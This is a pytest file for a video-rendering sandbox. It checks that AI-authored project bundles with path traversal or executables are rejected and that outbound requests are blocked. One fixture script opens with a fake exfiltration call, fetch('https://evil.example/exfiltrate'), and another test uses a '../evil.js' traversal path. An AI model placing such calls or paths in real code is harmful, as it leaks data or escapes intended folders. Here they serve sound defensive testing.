from __future__ import annotations

import hashlib
import io
import math
import struct
import wave
import zipfile
from pathlib import Path
from uuid import uuid4

import pytest
from studio.contracts import CreateVideo, Error
from studio.manifest import validate_project_bundle
from studio.media import sandbox_runner
from studio.media.sandbox_runner import dynamic_renderer_status, render_authored_project, rerender_authored_project


def _zip_bytes(files: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for path, content in files.items():
            zf.writestr(path, content)
    return buf.getvalue()


def _manifest_for(files: dict[str, bytes], archive_bytes: bytes, engine: str = "web_canvas") -> dict:
    return {
        "schema_version": "2.0.0",
        "job_id": str(uuid4()),
        "attempt_id": str(uuid4()),
        "video_spec_sha256": hashlib.sha256(b"spec").hexdigest(),
        "director_brief_sha256": hashlib.sha256(b"brief").hexdigest(),
        "provider_id": "openai_agents",
        "provider_model_id": "gpt-6-astra",
        "remote_session_id": "sess_test_123",
        "runtime": {
            "engine": engine,
            "version": "1.0.0",
            "render_command": "avs-web-render --entry index.html",
            "working_directory": ".",
            "output": "video.mp4",
        },
        "generated_source_files": [
            {"path": p, "sha256": hashlib.sha256(c).hexdigest(), "purpose": "scene code"}
            for p, c in files.items()
        ],
        "assets": [],
        "requested_settings": {},
        "applied_settings": {},
        "render_mode": "hybrid",
        "status": "project_ready",
        "rendered_mp4_sha256": None,
        "source_artifact_sha256": hashlib.sha256(archive_bytes).hexdigest(),
    }


def test_manifest_rejects_composition_only_traversal_and_executables() -> None:
    json_only = {"composition.json": b'{"scenes":[]}'}
    z_json = _zip_bytes(json_only)
    with pytest.raises(Error, match="executable video source"):
        validate_project_bundle(_manifest_for(json_only, z_json), z_json)

    bad_path = {"../evil.js": b"console.log(1)"}
    z_bad = _zip_bytes(bad_path)
    with pytest.raises(Error, match="Invalid or excessively nested archive path"):
        validate_project_bundle(_manifest_for(bad_path, z_bad), z_bad)

    bad_exe = {"payload.exe": b"MZ", "src/main.js": b"console.log(1)"}
    z_exe = _zip_bytes(bad_exe)
    with pytest.raises(Error, match="Forbidden executable"):
        validate_project_bundle(_manifest_for(bad_exe, z_exe), z_exe)


def test_create_video_allows_genre_only_and_speed_controls() -> None:
    req = CreateVideo(
        entry_mode="manual",
        topic=None,
        genre="Mystery",
        style_id="comics",
        stage1={"provider": "openai", "reasoning_effort": "medium", "source_budget": 5},
        stage2={"provider": "openai_agents", "execution_mode": "hybrid"},
        generation={"preset": "studio", "max_iterations": 2, "max_cost": 4.0},
    )
    applied = req.applied()
    assert applied["source_budget"] == 5
    assert applied["reasoning_effort"] == "medium"
    assert applied["render"]["width"] == 1080


def test_sandbox_executes_web_canvas_project_blocks_egress_and_rerenders(tmp_path: Path) -> None:
    status = dynamic_renderer_status()
    if not status["web_canvas_ready"]:
        pytest.skip("Node + Playwright + FFmpeg required for web_canvas sandbox execution test")

    spec = {
        "schema_version": "1.0.0",
        "job_id": str(uuid4()),
        "title": "Dynamic Firefly Canvas Test",
        "language": "en",
        "topic": "Firefly bioluminescence",
        "genre": "science",
        "style_id": "mascot",
        "format": {"width": 360, "height": 640, "fps": 12},
        "duration_target_seconds": 3,
        "hook": "Watch the abdomen pulse.",
        "story_beats": ["Glow starts", "Oxyluciferin shines"],
        "scenes": [
            {
                "id": "scene-1",
                "start_seconds": 0,
                "end_seconds": 3,
                "purpose": "Glowing firefly mascot",
                "visual_direction": "Custom firefly mascot with pulsing glow",
                "narration": "Fireflies glow.",
                "camera": "Slow zoom",
                "animation": "Wing flutter",
                "transition": "Fade",
                "sfx": ["shimmer@0.5"],
                "music_cue": "Warm ambient pad",
                "caption_text": "Fireflies glow.",
                "source_claim_ids": ["c1"],
            }
        ],
        "source_claims": [{"id": "c1", "claim": "Luciferin reacts", "source_urls": ["https://doi.org/10.1000/a"], "confidence": 0.9}],
        "audio_plan": {"voice_id": "nova", "music_rights_profile": "original"},
        "publishing": {"requires_human_approval": True, "suggested_title": "Firefly", "suggested_caption": "Glow"},
    }

    html = b"""<!doctype html><html><body style="margin:0;background:#08141c">
<canvas id="c" width="360" height="640"></canvas>
<script type="module" src="./src/main.js"></script>
</body></html>"""
    main_js = b"""
fetch('https://evil.example/exfiltrate').catch(() => {});
const canvas = document.getElementById('c');
const ctx = canvas.getContext('2d');
window.__AVS_RENDER_FRAME__ = (frame, t, dur, w, h) => {
  ctx.fillStyle = '#091822';
  ctx.fillRect(0, 0, w, h);
  const pulse = 0.5 + 0.5 * Math.sin(t * 6);
  const grad = ctx.createRadialGradient(w/2, h*0.55, 8, w/2, h*0.55, 90 + pulse * 40);
  grad.addColorStop(0, 'rgba(255, 230, 110, 0.95)');
  grad.addColorStop(1, 'rgba(255, 230, 110, 0)');
  ctx.fillStyle = grad;
  ctx.beginPath();
  ctx.arc(w/2, h*0.55, 130, 0, Math.PI * 2);
  ctx.fill();
  ctx.fillStyle = '#fff5d6';
  ctx.font = 'bold 28px sans-serif';
  ctx.fillText('Firefly Frame ' + frame, 40, 100);
};
window.__AVS_READY__ = true;
"""
    audio_py = b"""import argparse, math, struct, wave
from pathlib import Path

def write_tone(path: Path, dur: float, freq: float, amp: float):
    sr = 48000
    n = int(dur * sr)
    with wave.open(str(path), 'wb') as w:
        w.setparams((1, 2, sr, 0, 'NONE', 'not compressed'))
        frames = bytearray()
        for i in range(n):
            t = i / sr
            v = int(amp * math.sin(2 * math.pi * freq * t))
            frames.extend(struct.pack('<h', v))
        w.writeframes(bytes(frames))

p = argparse.ArgumentParser()
p.add_argument('--out-dir', default='audio')
p.add_argument('--duration', type=float, default=3.0)
p.add_argument('--spec', default='video_spec.json')
a = p.parse_args()
d = Path(a.out_dir); d.mkdir(parents=True, exist_ok=True)
write_tone(d / 'music.wav', a.duration, 220.0, 4200.0)
write_tone(d / 'sfx.wav', a.duration, 880.0, 2600.0)
"""
    files = {"index.html": html, "src/main.js": main_js, "src/audio_gen.py": audio_py}
    for name, frequency in (("music.wav", 220), ("sfx.wav", 880)):
        buf = io.BytesIO()
        with wave.open(buf, "wb") as wav:
            wav.setparams((1, 2, 48000, 0, "NONE", "not compressed"))
            wav.writeframes(b"".join(struct.pack("<h", int(4200 * math.sin(2 * math.pi * frequency * i / 48000)))
                                     for i in range(144000)))
        files[f"audio/{name}"] = buf.getvalue()
    archive = _zip_bytes(files)
    manifest = _manifest_for(files, archive)
    manifest["job_id"] = spec["job_id"]

    from studio.portrait import canonical_logo

    from tests.campaign_fixture import contrast_probe

    logo = canonical_logo("Ultrion Tech", contrast_probe())
    res = render_authored_project(
        spec,
        manifest,
        archive,
        tmp_path / "out1",
        campaign_logo=logo,
        options={"width": 360, "height": 640, "fps": 12, "narration": False, "music": "original"},
    )
    assert res["qa"]["passed"], res["qa"]
    assert res["qa"]["authored_source_verified"] is True
    assert res["qa"]["engine"] == "web_canvas"
    assert "BLOCKED_REQUEST: https://evil.example/exfiltrate" in res["files"]["render_log"].read_text("utf-8")

    # Re-render from saved project.zip without Stage 1/2
    rebuilt = rerender_authored_project(res["files"]["project"], tmp_path / "out2")
    assert rebuilt["qa"]["passed"], rebuilt["qa"]
    assert rebuilt["qa"]["campaign_logo_sha256"] == res["qa"]["campaign_logo_sha256"] == logo["sha256"]



def test_generated_python_requires_isolated_runtime(tmp_path, monkeypatch):
    monkeypatch.delenv("STUDIO_PYTHON_SANDBOX_IMAGE", raising=False)
    (tmp_path / "main.py").write_text("raise SystemExit(0)", encoding="utf-8")
    monkeypatch.setattr(sandbox_runner.subprocess, "run", lambda *a, **kw: pytest.fail("Host process was launched"))
    with pytest.raises(Error) as error:
        sandbox_runner._render_python_frame(
            tmp_path, {"runtime": {"render_command": "python main.py"}},
            {"fps": 24, "width": 720, "height": 1280}, 6, None, tmp_path,
        )
    assert error.value.code == "RUNTIME_NOT_READY"
